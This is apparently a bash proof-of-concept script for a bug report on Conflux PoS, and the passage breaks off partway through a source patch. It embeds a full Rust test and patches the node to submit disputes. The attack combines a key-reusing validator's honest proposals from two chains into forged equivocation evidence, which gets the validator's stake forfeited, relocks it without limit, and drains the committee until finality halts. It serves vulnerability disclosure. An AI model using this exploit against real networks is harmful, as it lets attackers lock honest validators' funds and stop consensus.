#!/usr/bin/env bash
# ============================================================================
# poc.sh — Cross-Chain Dispute Evidence Composition (Conflux PoS)
#
# FINDING
#   Dispute evidence carries no chain binding. chain_id exists only in the
#   RawTransaction envelope; it is absent from Block, BlockData, VoteData,
#   QuorumCert, LedgerInfo and DisputePayload. A validator that reuses its PoS
#   key on two chains signs ONE honest Proposal per (epoch, round) on EACH
#   chain. Both carry genuine proposer signatures by that validator, both name
#   the same author, both share epoch/round, and their block ids differ because
#   each certifies its own chain's tip. The composed pair therefore satisfies
#   EVERY post-CIP-173 requirement.
#
#   The victim equivocates on NEITHER chain. The equivocation is manufactured
#   by composing evidence across chains.
#
#   UNBOUNDED LOCK. The CIP-173 replay watermark refuses a repeat of the SAME
#   offence epoch, but admits any STRICTLY LATER one. A dual-chain validator
#   keeps producing fresh (epoch, round) collisions, so the attacker can
#   dispute again at each new epoch. relock_all() floors every stake item to
#   max(own_exit_view, now + dispute_locked_views), so each dispute pushes the
#   unlock deadline further out. The lock is not a bounded six months: it
#   persists for as long as the victim keeps operating on both chains.
#
# PROOF STRUCTURE
#   Phase 1  Two independent PosState chains sharing validator keys.
#            Deterministic and authoritative: verification, clean attribution,
#            committee exclusion, rolling relock, full-committee halt, and the
#            complete fund cycle across BOTH deadlines.
#   Phase 2  Two independent 4-node localnets registering identical validator
#            keys. Evidence is composed from each network's real certified tip
#            and submitted as ONE ordinary dispute transaction on chain B.
#
# ROLE SEPARATION
#   Proposal signing plays the VALIDATOR: the harness controls the local test
#   genesis, so it signs exactly as that validator's node would. The ATTACK
#   path receives only the two public blocks and the victim's public registry
#   keys; it never signs as the victim.
#
# USAGE
#   ./poc.sh                  full proof
#   POC_PHASE2=0 ./poc.sh     Phase 1 only
#   POC_TRIES=3 ./poc.sh      more fresh networks per stage
# ============================================================================
set -euo pipefail
ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$ROOT_DIR"; export ROOT_DIR

EXECUTOR_DIR="$ROOT_DIR/crates/pos/consensus/executor"
OUT="$ROOT_DIR/poc-output"; mkdir -p "$OUT"
export POC_PHASE2="${POC_PHASE2:-1}"
export POC_TRIES="${POC_TRIES:-2}"

echo "=================================================================="
echo " CROSS-CHAIN DISPUTE EVIDENCE COMPOSITION"
echo "=================================================================="

# ---------------------------------------------------------------------------
# [0/8] Preflight — pin every API the proof depends on
# ---------------------------------------------------------------------------
BD="$ROOT_DIR/crates/pos/consensus/consensus-types/src/block_data.rs"
VC="$ROOT_DIR/crates/pos/types/types/src/validator_config.rs"
VS="$ROOT_DIR/crates/pos/types/types/src/validator_signer.rs"
KF="$ROOT_DIR/crates/pos/crypto/crypto/src/key_file.rs"
grep -q 'pub fn new_proposal'  "$BD" || { echo "[!] BlockData::new_proposal not public"; exit 1; }
grep -q 'ConsensusPrivateKey'  "$VC" || { echo "[!] ConsensusPrivateKey absent"; exit 1; }
grep -q 'pub fn new'           "$VS" || { echo "[!] ValidatorSigner::new absent"; exit 1; }
grep -q 'pub fn load_pri_key'  "$KF" || { echo "[!] key_file::load_pri_key absent"; exit 1; }
command -v cargo >/dev/null || { echo "ERROR: cargo missing"; exit 1; }
CRATE_NAME="$(awk -F\" '/^name[[:space:]]*=/{print $2; exit}' "$EXECUTOR_DIR/Cargo.toml" | tr '-' '_')"
CRATE_NAME="${CRATE_NAME:-executor}"
echo "[0/8] preflight OK   executor crate = $CRATE_NAME"
rm -f "$OUT/chainA-PASS.txt" "$OUT/chainB-PASS.txt" "$OUT/phase2-status.json"

# ---------------------------------------------------------------------------
# [1/8] Static evidence: no chain binding anywhere in the evidence graph
# ---------------------------------------------------------------------------
echo "[1/8] Chain-binding audit..."
{
  set +e +o pipefail
  echo "=== CHAIN-BINDING AUDIT :: $(date -u +%FT%TZ) ==="
  echo "Question: does any field of the signed evidence bind it to a chain?"
  echo
  CT="$ROOT_DIR/crates/pos/consensus/consensus-types/src"
  TT="$ROOT_DIR/crates/pos/types/types/src"
  for f in "$CT/block.rs" "$CT/block_data.rs" "$CT/vote_data.rs" \
           "$CT/quorum_cert.rs" "$TT/ledger_info.rs" "$TT/block_info.rs"; do
    if [ -f "$f" ]; then
      printf '  %-56s chain_id hits = %s\n' "${f#$ROOT_DIR/}" "$(grep -c chain_id "$f")"
    else
      printf '  %-56s FILE ABSENT\n' "${f#$ROOT_DIR/}"
    fi
  done
  echo
  echo "--- DisputePayload: the evidence container ---"
  grep -n -A8 'pub struct DisputePayload' "$TT/transaction/mod.rs"
  echo
  echo "--- chain_id appears in the transaction ENVELOPE only ---"
  grep -n 'chain_id' "$TT/transaction/mod.rs" | head -6
  echo
  echo "--- every post-CIP-173 evidence check ---"
  awk '/fn verify_dispute_proposal/,/^}/' "$ROOT_DIR/crates/pos/consensus/executor/src/vm.rs" | head -40
  echo
  echo "--- the proposer's signed surface ---"
  grep -n -A10 'pub struct BlockDataUnchecked' "$BD"
  echo
  echo "--- the replay watermark: strictly-later epoch, not different evidence ---"
  awk '/fn check_dispute_admissible/,/^    }/' "$TT/term_state.rs" | head -40
  echo
  echo "--- relock_all: flooring, so the deadline only moves forward ---"
  awk '/fn relock_all/,/^    }/' "$TT/term_state/lock_status.rs" | head -40
  echo
  echo "--- validator key storage: encrypted PKCS#8, empty password in test mode ---"
  sed -n '22,46p' "$KF"
  echo
  echo "  VERDICT: the checks are (1) Proposal type (2) author == accused"
  echo "  (3) valid proposer signature over block_data (4) same epoch/round"
  echo "  (5) distinct block ids. None binds a chain, and the embedded quorum"
  echo "  certificate is not verified at all. A pair composed across two"
  echo "  chains passes all five, at every new epoch, indefinitely."
} > "$OUT/chain-binding.txt" 2>&1
echo "      -> $OUT/chain-binding.txt"

# ---------------------------------------------------------------------------
# [2/8] Phase 1 — two independent PosState chains
# ---------------------------------------------------------------------------
echo "[2/8] Writing Phase 1..."
mkdir -p "$EXECUTOR_DIR/tests"
cat > "$EXECUTOR_DIR/tests/crosschain_dispute.rs" <<'RUST_EOF'
//! ===========================================================================
//! Cross-chain dispute evidence composition. CIP-173 IS ACTIVE.
//!
//! Two independent PosState chains register the SAME validator keys (operator
//! key reuse). The victim proposes honestly on each. Composing one Proposal
//! from each chain produces evidence that passes every post-CIP-173 check.
//!
//! The replay watermark refuses a repeat of the SAME offence epoch but admits
//! any strictly later one, and relock_all() floors stake to the new deadline.
//! A dual-chain validator keeps producing fresh collisions, so the lock rolls
//! forward without bound.
//!
//! Real BLS12-381, real BCS, real PosState, real verify_dispute /
//! validate_dispute / forfeit_node / next_view. No stubs, no mocks.
//! ===========================================================================
use std::collections::BTreeMap;
use consensus_types::{
    block::Block, block_data::BlockData, quorum_cert::QuorumCert, vote_data::VoteData,
};
use diem_crypto::hash::{CryptoHash, HashValue};
use diem_types::{
    account_address::{from_consensus_public_key, AccountAddress},
    block_info::{BlockInfo, PivotBlockDecision},
    ledger_info::{LedgerInfo, LedgerInfoWithSignatures},
    term_state::{
        decode_dispute_event,
        pos_state_config::{PosStateConfig, PosStateConfigTrait, POS_STATE_CONFIG},
        NodeID, PosState, UnlockEvent,
    },
    transaction::{ConflictSignature, DisputePayload, RawTransaction, SignedTransaction},
    validator_config::{ConsensusPublicKey, ConsensusVRFPublicKey},
    validator_signer::ValidatorSigner,
};
use EXECUTOR_CRATE_PLACEHOLDER::vm::verify_dispute;

const M: u64 = u64::MAX;
const ROUND_PER_TERM: u64 = 60;
const TERM_MAX_SIZE: usize = 10_000;
const TERM_ELECTED_SIZE: usize = 50;
// Time constants are compressed so the FULL lock cycle is observed in one
// run. The corresponding mainnet values are printed at every step.
const IN_QUEUE: u64 = 200;              // mainnet: 10_080
const OUT_QUEUE: u64 = 200;             // mainnet: 10_080
const DISPUTE_LOCK: u64 = 600;          // mainnet: 518_400 (~6 months)
const MAINNET_OUT_QUEUE: u64 = 10_080;
const MAINNET_DISPUTE_LOCK: u64 = 518_400;
const NUM_VALIDATORS: usize = 4;
const VOTES: u64 = 1_000;               // 1 vote == 1000 CFX
const ATTACK_VIEW: u64 = 100;
const PROP_ROUND: u64 = 5;
const SEED_A: [u8; 32] = [0xA1; 32];
const SEED_B: [u8; 32] = [0xB2; 32];

#[derive(Clone)]
struct Actor {
    name: String,
    pk: ConsensusPublicKey,
    vrf_pk: ConsensusVRFPublicKey,
    addr: AccountAddress,
}

fn make_actor(name: &str, seed: u8) -> (Actor, ValidatorSigner) {
    let signer = ValidatorSigner::random([seed; 32]);
    let pk = signer.public_key();
    let vrf_pk = signer.vrf_public_key().expect("vrf public key");
    let addr = from_consensus_public_key(&pk, &vrf_pk);
    (Actor { name: name.into(), pk, vrf_pk, addr }, signer)
}

/// Each chain certifies its OWN tip, derived from that chain's genesis seed.
fn chain_qc(chain_seed: [u8; 32], epoch: u64) -> QuorumCert {
    let bi = BlockInfo::new(
        epoch, 0, HashValue::new(chain_seed), HashValue::zero(), 0, 0, None, None);
    let vd = VoteData::new(bi.clone(), bi.clone());
    let li = LedgerInfo::new(bi, vd.hash());
    QuorumCert::new(vd, LedgerInfoWithSignatures::new(li, BTreeMap::new()))
}

/// A GENUINE Proposal: authored by `addr`, signed with the victim's real key.
fn real_proposal(
    addr: AccountAddress, round: u64, qc: QuorumCert, signer: &ValidatorSigner,
) -> Block {
    let bd = BlockData::new_proposal(Vec::new(), addr, round, 1, qc);
    Block::new_proposal_from_block_data(bd, signer)
}

fn dispute_payload(v: &Actor, a: &Block, b: &Block) -> DisputePayload {
    DisputePayload {
        address: v.addr,
        bls_pub_key: v.pk.clone(),
        vrf_pub_key: v.vrf_pk.clone(),
        conflicting_votes: ConflictSignature::Proposal((
            bcs::to_bytes(a).unwrap(), bcs::to_bytes(b).unwrap())),
    }
}

fn banner(s: &str) {
    println!("\n{}", "=".repeat(92));
    println!("  {}", s);
    println!("{}", "=".repeat(92));
}

fn snapshot(state: &PosState, actors: &[Actor], title: &str) {
    banner(title);
    println!("  view = {}    epoch = {}", state.current_view(), state.epoch_state().epoch);
    println!("  {:<13}{:>12}{:>12}{:>12}{:>14}",
        "actor", "available", "unlocked", "forfeited", "exempt");
    println!("  {}", "-".repeat(63));
    for a in actors {
        let ls = state.account_node_data(a.addr).unwrap().lock_status();
        println!("  {:<13}{:>12}{:>12}{:>12}{:>14}",
            a.name, ls.available_votes(), ls.unlocked_votes(), ls.forfeited(),
            match ls.exempt_from_forfeit() {
                None => "None".to_string(),
                Some(v) => format!("Some({})", v),
            });
    }
    let v = state.epoch_state().verifier();
    println!("\nACTIVE COMMITTEE: members = {}   total_power = {}   quorum = {}",
        v.len(), v.total_voting_power(), v.quorum_voting_power());
}

fn advance(
    state: &mut PosState, target: u64, watch: AccountAddress, verbose: bool,
) -> (Vec<(u64, u64, usize, u64)>, usize) {
    let mut epochs = vec![];
    let mut unlocks = 0usize;
    while state.current_view() < target {
        let es = state.next_view().expect("next_view");
        for ev in state.get_unlock_events() {
            if *ev.key() == UnlockEvent::event_key() {
                if let Ok(u) = UnlockEvent::from_bytes(ev.event_data()) {
                    if u.node_id == watch { unlocks += 1; }
                }
            }
        }
        if let Some(es) = es {
            let v = es.verifier();
            epochs.push((state.current_view(), es.epoch, v.len(), v.total_voting_power()));
            if verbose {
                println!("    [epoch change] view={:<5} epoch={:<3} members={:<3} power={}",
                    state.current_view(), es.epoch, v.len(), v.total_voting_power());
            }
        }
    }
    (epochs, unlocks)
}

/// The full executor-side dispute path, exactly as a validator runs it.
fn submit_dispute(
    state: &mut PosState, payload: &DisputePayload, attacker: &Actor,
    attacker_signer: &ValidatorSigner, view: u64,
) -> Option<u64> {
    let raw = RawTransaction::new_dispute(attacker.addr, payload.clone());
    let sig = attacker_signer.sign(&raw);
    let signed = SignedTransaction::new(raw, attacker.pk.clone(), sig);
    assert!(state.validate_dispute_simple(&attacker.addr, &attacker.pk).is_none(),
        "mempool must admit a registered sender");
    signed.check_signature().expect("real BLS signature verifies");
    let offense = verify_dispute(payload, view)?;
    state.validate_dispute(payload, offense).expect("validate_dispute");
    let event = if POS_STATE_CONFIG.cip173_active(view) {
        payload.to_event_v2(offense)
    } else { payload.to_event() };
    let (node_id, off) = decode_dispute_event(&event).unwrap().unwrap();
    state.forfeit_node(&node_id, off).expect("forfeit_node");
    Some(offense)
}

#[test]
fn crosschain_dispute_evidence() {
    POS_STATE_CONFIG.set(PosStateConfig::new(
        ROUND_PER_TERM, TERM_MAX_SIZE, TERM_ELECTED_SIZE, IN_QUEUE, OUT_QUEUE,
        M, 0, 0, M, M, M, 0, 0, ROUND_PER_TERM,
        0,              // cip156_transition_view  = ACTIVE
        DISPUTE_LOCK,   // cip156_dispute_locked_views
        0,              // cip173_transition_view  = ACTIVE
    )).expect("POS_STATE_CONFIG set once");

    banner("CROSS-CHAIN DISPUTE EVIDENCE COMPOSITION");
    println!("  pos_cip173_transition_view : 0  (CIP-173 ACTIVE — NOT the pre-gate bug)");
    println!("  pos_cip156_transition_view : 0  (CIP-156 ACTIVE — penalty is a RELOCK)");
    println!("  dispute lock (test)        : {} views   [mainnet: {} = ~6 months]",
        DISPUTE_LOCK, MAINNET_DISPUTE_LOCK);
    println!("  out queue (test)           : {} views   [mainnet: {}]",
        OUT_QUEUE, MAINNET_OUT_QUEUE);

    banner("STEP 1 — NORMAL FLOW: two chains, same validators, attacker registers on B");
    let mut actors = Vec::new();
    let mut signers = Vec::new();
    for i in 0..NUM_VALIDATORS {
        let (a, s) = make_actor(&format!("validator{}", i + 1), (i + 1) as u8);
        actors.push(a); signers.push(s);
    }
    let (attacker, attacker_signer) = make_actor("attacker", 200);
    let nodes: Vec<(NodeID, u64)> = actors.iter()
        .map(|a| (NodeID::new(a.pk.clone(), a.vrf_pk.clone()), VOTES)).collect();
    let committee: Vec<(AccountAddress, u64)> =
        actors.iter().map(|a| (a.addr, VOTES)).collect();
    let mut chain_a = PosState::new(SEED_A.to_vec(), nodes.clone(), committee.clone(),
        PivotBlockDecision::default());
    let mut chain_b = PosState::new(SEED_B.to_vec(), nodes.clone(), committee.clone(),
        PivotBlockDecision::default());
    chain_b.register_node(NodeID::new(attacker.pk.clone(), attacker.vrf_pk.clone()))
        .expect("register attacker");
    chain_b.update_voting_power(&attacker.addr, 1).expect("attacker stake");
    println!("  {} validators x {} votes ({} CFX each) on BOTH chains",
        NUM_VALIDATORS, VOTES, VOTES * 1000);
    println!("  attacker registered on chain B with 1 vote (1000 CFX). No operator role.");
    advance(&mut chain_a, ATTACK_VIEW, actors[0].addr, false);
    advance(&mut chain_b, ATTACK_VIEW, actors[0].addr, true);
    let mut all = actors.clone(); all.push(attacker.clone());
    snapshot(&chain_b, &all, "BEFORE EXPLOIT — chain B, healthy");
    assert_eq!(chain_b.epoch_state().verifier().total_voting_power(),
        (NUM_VALIDATORS as u64) * VOTES);

    banner("STEP 2 — HONEST PROPOSALS: one per chain at the same (epoch, round)");
    let epoch = chain_b.epoch_state().epoch;
    let view = chain_b.current_view();
    assert_eq!(epoch, chain_a.epoch_state().epoch);
    let victim = &actors[0];
    let v_signer = &signers[0];
    let ba = real_proposal(victim.addr, PROP_ROUND, chain_qc(SEED_A, epoch), v_signer);
    let bb = real_proposal(victim.addr, PROP_ROUND, chain_qc(SEED_B, epoch), v_signer);
    let produced_on_b = vec![bb.id()];
    assert!(ba.signature().is_some() && bb.signature().is_some());
    assert_ne!(ba.id(), bb.id());
    assert!(!produced_on_b.contains(&ba.id()));
    println!("  chain A proposal id : {}", ba.id());
    println!("  chain B proposal id : {}", bb.id());
    println!("  author (both)       : {}", victim.addr);
    println!("  epoch / round       : {} / {}", epoch, PROP_ROUND);
    println!("  signatures          : genuine BLS by the victim on BOTH");
    println!("  blocks produced on B: {} (no equivocation on B)", produced_on_b.len());

    banner("STEP 3 — ATTACK: compose one block from each chain, submit on chain B");
    let payload = dispute_payload(victim, &ba, &bb);
    let before_avail = chain_b.account_node_data(victim.addr).unwrap()
        .lock_status().available_votes();
    let offense = submit_dispute(&mut chain_b, &payload, &attacker, &attacker_signer, view);
    println!("  mempool admit : OK (registered sender)");
    println!("  BLS signature : OK (attacker's own key)");
    println!("  verify_dispute(CIP-173 ACTIVE) = {:?}", offense);
    assert!(offense.is_some(), "the composed cross-chain pair was rejected");
    println!("  >>> ACCEPTED. The victim equivocated on NEITHER chain.");
    snapshot(&chain_b, &all, "AFTER EXPLOIT — same view, immediate effect");
    let after_avail = chain_b.account_node_data(victim.addr).unwrap()
        .lock_status().available_votes();
    println!("\nvalidator1 availableVotes : {} -> {}", before_avail, after_avail);
    assert_eq!(after_avail, 0);
    for a in &actors[1..] {
        assert_eq!(chain_b.account_node_data(a.addr).unwrap().lock_status().available_votes(),
            VOTES, "collateral change on an untargeted validator");
    }
    println!("  attribution: ONLY the targeted validator changed. Clean.");

    banner("STEP 3b — NEGATIVE CONTROLS: same verifier, same gate, same victim");
    let same_chain = dispute_payload(victim, &bb, &bb);
    let r1 = verify_dispute(&same_chain, view);
    println!("  single-chain pair (identical block ids)      -> {:?}", r1);
    assert!(r1.is_none());
    let other = real_proposal(actors[1].addr, PROP_ROUND, chain_qc(SEED_A, epoch), &signers[1]);
    let r2 = verify_dispute(&dispute_payload(victim, &other, &bb), view);
    println!("  pair authored by a different validator       -> {:?}", r2);
    assert!(r2.is_none());
    println!("  >>> The verifier is NOT broken: both controls are rejected.");
    println!("  >>> It accepts ONLY the cross-chain composition — that is the bug.");

    banner("STEP 4 — IMPACT 1: next term boundary, chain B committee");
    let target = ((view / ROUND_PER_TERM) + 2) * ROUND_PER_TERM;
    let (eps, _) = advance(&mut chain_b, target, victim.addr, true);
    let last = eps.last().expect("a new epoch must start");
    println!("\nnew epoch {} -> members = {}  total_power = {}", last.1, last.2, last.3);
    assert_eq!(last.2, NUM_VALIDATORS - 1);
    assert!(last.3 > 0);
    println!("  >>> validator1 EXCLUDED. Chain B still finalizes: targeted griefing.");

    // -----------------------------------------------------------------------
    // ROLLING RELOCK. The victim keeps behaving honestly on both chains, so at
    // every new epoch it produces a fresh pair of genuinely-signed proposals.
    // The CIP-173 watermark (check_dispute_admissible) refuses a repeat of the
    // SAME offence epoch, but admits any STRICTLY LATER one -- it bounds
    // replays, not a stream of new offences. relock_all() then floors every
    // stake item to max(own_exit_view, now + dispute_locked_views), so the
    // unlock deadline moves forward again.
    //
    // The deadline is measured BEHAVIOURALLY in STEP 6, using only the public
    // LockStatus API: nothing releases at the FIRST deadline, and the stake
    // releases only at the SECOND. The arithmetic below is derived from the
    // config set above and is verified by those observations.
    // -----------------------------------------------------------------------
    banner("STEP 4b — IMPACT 2: fresh cross-chain evidence ROLLS the relock forward");
    let v_second = chain_b.current_view();
    let e_new = chain_b.epoch_state().epoch;
    assert!(e_new > epoch,
        "a strictly later offence epoch is required ({} -> {})", epoch, e_new);
    let d1 = view + DISPUTE_LOCK;      // unlock deadline set by dispute #1
    let d2 = v_second + DISPUTE_LOCK;  // unlock deadline set by dispute #2
    println!("  dispute #1 : view {}  offence epoch {}  ->  unlock deadline {}",
        view, epoch, d1);
    println!("  dispute #2 : view {}  offence epoch {}  ->  unlock deadline {}",
        v_second, e_new, d2);
    assert!(d2 > d1, "the second deadline must be strictly later");

    // The victim proposes honestly again, on both chains, at the new epoch.
    let ba2 = real_proposal(victim.addr, PROP_ROUND, chain_qc(SEED_A, e_new), v_signer);
    let bb2 = real_proposal(victim.addr, PROP_ROUND, chain_qc(SEED_B, e_new), v_signer);
    assert_ne!(ba2.id(), ba.id(), "this must be FRESH evidence, not a replay");
    assert_ne!(bb2.id(), bb.id());
    assert_ne!(ba2.id(), bb2.id());
    let payload2 = dispute_payload(victim, &ba2, &bb2);
    let r_second = submit_dispute(
        &mut chain_b, &payload2, &attacker, &attacker_signer, v_second);
    println!("  re-dispute at a later epoch: verify_dispute = {:?}", r_second);
    assert!(r_second.is_some(), "re-dispute at a later epoch must be admissible");
    assert_eq!(r_second.unwrap(), e_new);
    println!("  >>> ACCEPTED AGAIN. Same victim, same honest behaviour, new epoch.");
    println!("  >>> unlock deadline moved {} -> {}  (+{} views)", d1, d2, d2 - d1);
    println!("  >>> mainnet equivalent: +{} views (~6 months) PER dispute",
        MAINNET_DISPUTE_LOCK);

    // CONTROL: replaying the ORIGINAL evidence must still be refused. This is
    // what separates the finding from a replay-protection bug. The watermark
    // works; it simply does not bound a stream of NEW cross-chain offences.
    let replay_offense = verify_dispute(&payload, v_second);
    assert!(replay_offense.is_some(),
        "the original evidence is still well-formed; only admissibility differs");
    let replay_admitted = chain_b.validate_dispute(&payload, replay_offense.unwrap());
    println!("  replay of the ORIGINAL epoch-{} evidence -> rejected = {}",
        epoch, replay_admitted.is_err());
    assert!(replay_admitted.is_err(),
        "a replay of the same offence epoch must be refused by the watermark");
    println!("  >>> Replay IS blocked. Fresh cross-chain evidence is NOT.");
    println!("  >>> The lock is therefore UNBOUNDED while the victim keeps");
    println!("      operating on both chains. Proven behaviourally in STEP 6.");

    banner("STEP 5 — IMPACT 3: repeat against every validator -> PoS finality halts");
    let e2 = chain_b.epoch_state().epoch;
    let v2 = chain_b.current_view();
    for i in 1..NUM_VALIDATORS {
        let a = &actors[i];
        let xa = real_proposal(a.addr, PROP_ROUND, chain_qc(SEED_A, e2), &signers[i]);
        let xb = real_proposal(a.addr, PROP_ROUND, chain_qc(SEED_B, e2), &signers[i]);
        let r = submit_dispute(&mut chain_b, &dispute_payload(a, &xa, &xb),
            &attacker, &attacker_signer, v2);
        println!("  {:<12} verify_dispute = {:?} -> FORFEITED", a.name, r);
        assert!(r.is_some());
    }
    let mut target2 = ((v2 / ROUND_PER_TERM) + 1) * ROUND_PER_TERM;
    if target2 <= v2 { target2 += ROUND_PER_TERM; }
    let (eps2, _) = advance(&mut chain_b, target2, victim.addr, true);
    let l2 = eps2.last().expect("boundary");
    println!("\nnew epoch {} -> members = {}  total_power = {}", l2.1, l2.2, l2.3);
    assert_eq!(l2.2, 0); assert_eq!(l2.3, 0);
    println!("  >>> NO VALIDATOR HAS VOTING POWER. No QC can form.");
    println!("  >>> PoS FINALITY HALTS. PoW blocks can no longer be finalized.");

    banner("STEP 6 — IMPACT 4: normal maturity AND the first deadline both suppressed");
    let normal_maturity = view + OUT_QUEUE;
    println!("  dispute #1 filed at view   : {}", view);
    println!("  normal withdrawal maturity : {}  (mainnet: +{})",
        normal_maturity, MAINNET_OUT_QUEUE);
    println!("  dispute #1 unlock deadline : {}  (mainnet: +{})", d1, MAINNET_DISPUTE_LOCK);
    println!("  dispute #2 unlock deadline : {}  (rolled forward by {} views)", d2, d2 - d1);

    // (a) The normal withdrawal schedule.
    assert!(normal_maturity > chain_b.current_view(),
        "checkpoint must lie in the future, or the observation is vacuous");
    let (_, u_normal) = advance(&mut chain_b, normal_maturity, victim.addr, false);
    let ls = chain_b.account_node_data(victim.addr).unwrap().lock_status();
    println!("\nat NORMAL maturity (view {}):", chain_b.current_view());
    println!("    unlocked_votes()                = {}", ls.unlocked_votes());
    println!("    UnlockEvent emitted for victim1 = {}", u_normal);
    assert_eq!(u_normal, 0); assert_eq!(ls.unlocked_votes(), 0);
    println!("    >>> PoS does NOT tell the PoW staking contract to release.");
    println!("    >>> Staking.withdraw bails: 'not enough unlocked staking balance'.");

    // (b) The FIRST dispute's deadline. This is the rolling-relock proof: the
    //     original deadline comes and goes and nothing is released, because a
    //     second dispute on fresh cross-chain evidence pushed it out.
    assert!(d1 + 1 > chain_b.current_view(), "checkpoint must lie in the future");
    let (_, u_d1) = advance(&mut chain_b, d1 + 1, victim.addr, false);
    let ls_d1 = chain_b.account_node_data(victim.addr).unwrap().lock_status();
    println!("\nat the ORIGINAL dispute deadline (view {}):", chain_b.current_view());
    println!("    unlocked_votes()                = {}", ls_d1.unlocked_votes());
    println!("    UnlockEvent emitted for victim1 = {}", u_d1);
    assert_eq!(u_d1, 0,
        "the rolled relock must suppress release at the ORIGINAL deadline");
    assert_eq!(ls_d1.unlocked_votes(), 0);
    println!("    >>> The first dispute's deadline PASSED and NOTHING released.");
    println!("    >>> The second dispute pushed it out. This is a ROLLING lock,");
    println!("        not a bounded six-month penalty.");

    // (c) The rolled deadline. Funds release only here.
    assert!(d2 + 1 > chain_b.current_view(), "checkpoint must lie in the future");
    let (_, u_d2) = advance(&mut chain_b, d2 + 1, victim.addr, false);
    let ls2 = chain_b.account_node_data(victim.addr).unwrap().lock_status();
    println!("\nat the ROLLED deadline (view {}):", chain_b.current_view());
    println!("    unlocked_votes()                = {}", ls2.unlocked_votes());
    println!("    UnlockEvent emitted for victim1 = {}", u_d2);
    assert!(u_d2 >= 1); assert_eq!(ls2.unlocked_votes(), VOTES);
    println!("    >>> Funds release only after the LAST dispute's lock.");
    println!("    >>> Each new dispute adds {} views (~6 months) on mainnet.",
        MAINNET_DISPUTE_LOCK);
    println!("    >>> N disputes => ~6N months. The victim's only escape is to");
    println!("        stop using the same key on two chains, i.e. abandon one");
    println!("        of its deployments.");

    banner("VERDICT");
    println!("  gate state         : CIP-173 ACTIVE, CIP-156 ACTIVE (post-fix)");
    println!("  victim misbehaviour: NONE on either chain, at any epoch");
    println!("  attacker cost      : 1000 CFX stake + {} ordinary transactions",
        NUM_VALIDATORS + 1);
    println!("  root cause         : dispute evidence carries no chain binding");
    println!("  impact 1           : targeted validator excluded from the committee");
    println!("  impact 2           : relock ROLLS forward on each fresh offence epoch");
    println!("  impact 3           : committee emptied -> PoS finality HALT");
    println!("  impact 4           : release suppressed at normal maturity AND at the");
    println!("                       first dispute deadline; only the last one pays");
    println!("  controls           : single-chain REJECTED, foreign author REJECTED,");
    println!("                       same-epoch replay REJECTED (watermark works)");
    println!("  RESULT             : CONFIRMED — SURVIVES CIP-173, LOCK IS UNBOUNDED\n");
}
RUST_EOF
sed -i.bak "s/EXECUTOR_CRATE_PLACEHOLDER/${CRATE_NAME}/g" "$EXECUTOR_DIR/tests/crosschain_dispute.rs"
rm -f "$EXECUTOR_DIR/tests/crosschain_dispute.rs.bak"

echo "[3/8] Running Phase 1..."
set +e
( cd "$EXECUTOR_DIR" && cargo test --release --test crosschain_dispute -- --nocapture --test-threads=1 ) \
  > "$OUT/phase1.txt" 2>&1
P1=$?
set -e
grep -E "STEP |verify_dispute|re-dispute|replay|deadline|availableVotes|unlocked_votes|UnlockEvent|attribution|>>>|RESULT|panicked|^error" \
  "$OUT/phase1.txt" | sed 's/^/    /' || true
[ "$P1" -eq 0 ] || { echo "    Phase 1 FAILED — see $OUT/phase1.txt"; exit 1; }
echo "    >>> Phase 1 PASS"

if [ "$POC_PHASE2" != "1" ]; then
  echo "=================================================================="
  echo " RESULT: $OUT/phase1.txt   AUDIT: $OUT/chain-binding.txt"
  echo "=================================================================="
  exit 0
fi

# ---------------------------------------------------------------------------
# [4/8] Dispute-submission transport + node binaries + evidence signer
#
# The node ships test hooks for forcing proposals and votes, but none for
# submitting a dispute transaction. We register one, modelled exactly on the
# path the equivocation detector already uses: sign with the validator's own
# key and hand the transaction to tx_sender. Nothing in consensus,
# verification or execution is altered.
# ---------------------------------------------------------------------------
echo "[4/8] Registering the dispute-submission hook..."
python3 - <<'HOOK_EOF'
import os, sys
W = os.environ["ROOT_DIR"]
added, present, failed = [], [], []

def load(p): return open(os.path.join(W, p)).read()
def save(p, s):
    full = os.path.join(W, p)
    bak = full + ".orig"
    if not os.path.exists(bak):
        open(bak, "w").write(load(p))
    open(full, "w").write(s)

def register(p, anchor, insert, marker, tag):
    try:
        src = load(p)
    except IOError:
        failed.append("%s: file missing %s" % (tag, p)); return
    if marker in src:
        present.append(tag); return
    n = src.count(anchor)
    if n != 1:
        failed.append("%s: anchor count=%d (expected 1)" % (tag, n)); return
    save(p, src.replace(anchor, insert + anchor, 1))
    added.append(tag)

register("crates/cfxcore/core/src/pos/consensus/util/mod.rs",
    "    /// Trigger propose_timeout\n    ProposalTimeOut,",
    '''    /// Sign the given dispute payload with this validator's key and feed
    /// it into the pos mempool through the same channel the equivocation
    /// detector uses. Everything downstream (proposal, vote, QC, commit,
    /// dispute execution) is untouched protocol code.
    ForceDisputeTx(TransactionPayload),
''',
    "ForceDisputeTx(TransactionPayload),", "TestCommand variant")

register("crates/cfxcore/core/src/pos/consensus/epoch_manager.rs",
    "            TestCommand::ProposalTimeOut => {",
    '''            TestCommand::ForceDisputeTx(payload) => {
                let p = self.processor_mut();
                p.force_dispute_tx(payload).await
            }
''',
    "TestCommand::ForceDisputeTx(payload) => {", "epoch_manager dispatch")

register("crates/cfxcore/core/src/pos/consensus/round_manager.rs",
    "    pub fn get_chosen_proposal(&self) -> anyhow::Result<Option<Block>> {",
    '''    /// Sign the given dispute payload with this validator's key and feed
    /// it into the pos mempool, exactly as the equivocation detector does
    /// when it observes a double vote.
    pub async fn force_dispute_tx(
        &mut self, payload: TransactionPayload,
    ) -> anyhow::Result<()> {
        let dispute_payload = match payload {
            TransactionPayload::Dispute(dp) => dp,
            _ => anyhow::bail!("force_dispute_tx expects a Dispute payload"),
        };
        let proposal_generator = self.proposal_generator.as_ref().ok_or(
            anyhow::anyhow!("Non-validator cannot sign dispute tx"),
        )?;
        let raw_tx = RawTransaction::new_dispute(
            proposal_generator.author(),
            dispute_payload,
        );
        let signed_tx =
            raw_tx.sign(&proposal_generator.private_key)?.into_inner();
        let (tx, rx) = oneshot::channel();
        self.tx_sender.send((signed_tx, tx)).await?;
        rx.await??;
        diem_info!("force_dispute_tx: dispute submitted to pos mempool");
        Ok(())
    }

''',
    "pub async fn force_dispute_tx(", "RoundManager::force_dispute_tx")

register("crates/cfxcore/core/src/consensus/pos_handler.rs",
    "    pub fn trigger_timeout(&self, timeout_type: String) -> anyhow::Result<()> {",
    '''    /// Feed the composed dispute into the pos mempool (the equivocation
    /// detector's channel).
    pub fn force_dispute_tx(
